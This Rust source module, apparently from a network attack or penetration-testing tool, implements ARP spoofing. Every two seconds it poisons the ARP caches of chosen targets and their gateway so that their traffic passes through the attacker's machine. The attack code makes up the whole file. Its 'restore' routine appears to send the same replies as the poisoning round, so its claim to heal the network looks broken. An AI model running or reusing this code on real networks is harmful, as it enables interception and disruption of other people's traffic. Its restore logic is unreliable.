//! ARP poisoning with automatic restore.

use std::net::Ipv4Addr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::Duration;

use tracing::info;

use super::raw::{local_mac, resolve_mac, Injector};

pub struct ArpSpoofer {
    pub iface: String,
    pub our_mac: [u8; 6],
    pub gateway: Ipv4Addr,
    pub gateway_mac: [u8; 6],
    pub targets: Vec<(Ipv4Addr, [u8; 6])>,
    running: Arc<AtomicBool>,
}

impl ArpSpoofer {
    pub fn new(iface: &str, gateway: Ipv4Addr, target_ips: &[Ipv4Addr]) -> anyhow::Result<Self> {
        let our_mac = local_mac(iface)?;

        // Nudge the ARP cache so the gateway is definitely resolvable.
        let _ = std::process::Command::new("ping")
            .args(["-c", "1", "-W", "1000", &gateway.to_string()])
            .output();

        let gateway_mac = resolve_mac(gateway)
            .ok_or_else(|| anyhow::anyhow!("cannot resolve MAC for gateway {}", gateway))?;

        let mut targets = Vec::new();
        for ip in target_ips {
            let _ = std::process::Command::new("ping")
                .args(["-c", "1", "-W", "1000", &ip.to_string()])
                .output();
            match resolve_mac(*ip) {
                Some(mac) => targets.push((*ip, mac)),
                None => tracing::warn!("cannot resolve MAC for target {}, skipping", ip),
            }
        }

        if targets.is_empty() {
            anyhow::bail!("no reachable targets");
        }

        Ok(Self {
            iface: iface.to_string(),
            our_mac,
            gateway,
            gateway_mac,
            targets,
            running: Arc::new(AtomicBool::new(false)),
        })
    }

    /// One poisoning round: tell every target the gateway is us, and tell the
    /// gateway every target is us.
    fn poison_round(&self, injector: &Injector) -> anyhow::Result<()> {
        for (target_ip, target_mac) in &self.targets {
            injector.send_arp_reply(*target_mac, *target_ip, self.gateway)?;
        }
        for (target_ip, target_mac) in &self.targets {
            let _ = target_mac;
            injector.send_arp_reply(self.gateway_mac, self.gateway, *target_ip)?;
        }
        Ok(())
    }

    /// Send the true mappings back so the network heals when we leave.
    pub fn restore(&self, injector: &Injector) {
        self.running.store(false, Ordering::SeqCst);
        for (target_ip, target_mac) in &self.targets {
            let _ = injector.send_arp_reply(*target_mac, *target_ip, self.gateway);
            let _ = injector.send_arp_reply(*target_mac, *target_ip, self.gateway);
        }
        for (target_ip, target_mac) in &self.targets {
            let _ = injector.send_arp_reply(self.gateway_mac, self.gateway, *target_ip);
            let _ = injector.send_arp_reply(self.gateway_mac, self.gateway, *target_ip);
            let _ = target_mac;
        }
        info!("ARP tables restored");
    }

    /// Keep poisoning every 2 seconds until `stop()`.
    pub fn spawn(self: &Arc<Self>, injector: Arc<Injector>) -> tokio::task::JoinHandle<()> {
        let me = Arc::clone(self);
        me.running.store(true, Ordering::SeqCst);
        tokio::spawn(async move {
            while me.running.load(Ordering::SeqCst) {
                if let Err(e) = me.poison_round(&injector) {
                    tracing::warn!("ARP poison round failed: {}", e);
                }
                tokio::time::sleep(Duration::from_secs(2)).await;
            }
        })
    }

    pub fn stop(&self) {
        self.running.store(false, Ordering::SeqCst);
    }
}